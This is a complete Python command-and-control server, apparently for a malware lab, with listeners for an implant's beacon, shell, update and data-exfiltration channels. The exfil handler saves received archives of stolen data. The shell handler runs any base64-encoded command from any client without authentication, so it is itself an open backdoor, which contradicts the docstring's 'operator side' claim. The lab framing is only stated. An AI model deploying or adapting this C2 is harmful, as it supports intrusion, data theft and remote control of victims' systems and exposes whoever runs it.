#!/usr/bin/env python3
"""Companion C2 for the Kali VM.

Binds 0.0.0.0 for the ports the implant uses:
  3778  beacon (logs the small fixed-size JSON poll)
  5001  shell  (base64 line protocol; runs the command)
  5002  update poll
  9999  exfil  (8-byte big-endian length + tar.gz; saved to ./exfil-<ts>.tgz)

This is the operator side of the lab, not the malware.
"""
import base64, socketserver, subprocess, threading, time
from pathlib import Path

OUT = Path(__file__).resolve().parent


class Beacon(socketserver.StreamRequestHandler):
    def handle(self):
        for raw in self.rfile:
            print(f"[beacon] {self.client_address[0]}: {raw.decode(errors='replace').strip()}", flush=True)


class Shell(socketserver.StreamRequestHandler):
    def handle(self):
        print(f"[shell] connect from {self.client_address[0]}", flush=True)
        for raw in self.rfile:
            cmd = base64.b64decode(raw.strip()).decode(errors="replace")
            print(f"[shell] $ {cmd}", flush=True)
            try:
                r = subprocess.run(cmd, shell=True, capture_output=True, timeout=20)
                out = r.stdout + r.stderr
            except subprocess.TimeoutExpired:
                out = b"timeout\n"
            self.wfile.write(base64.b64encode(out) + b"\n")
            self.wfile.flush()


class Update(socketserver.StreamRequestHandler):
    def handle(self):
        for raw in self.rfile:
            print(f"[update] {self.client_address[0]}: {raw.decode(errors='replace').strip()}", flush=True)


class Exfil(socketserver.StreamRequestHandler):
    def handle(self):
        n = int.from_bytes(self.rfile.read(8), "big")
        data = self.rfile.read(n)
        f = OUT / f"exfil-{int(time.time())}.tgz"
        f.write_bytes(data)
        print(f"[exfil] {self.client_address[0]} -> {f.name} ({n} bytes)", flush=True)


def serve(port, handler):
    socketserver.ThreadingTCPServer.allow_reuse_address = True
    socketserver.ThreadingTCPServer(("0.0.0.0", port), handler).serve_forever()


if __name__ == "__main__":
    print("[c2] listening on 3778 (beacon) 5001 (shell) 5002 (update) 9999 (exfil)", flush=True)
    for p, h in ((3778, Beacon), (5001, Shell), (5002, Update), (9999, Exfil)):
        threading.Thread(target=serve, args=(p, h), daemon=True).start()
    while True:
        time.sleep(3600)
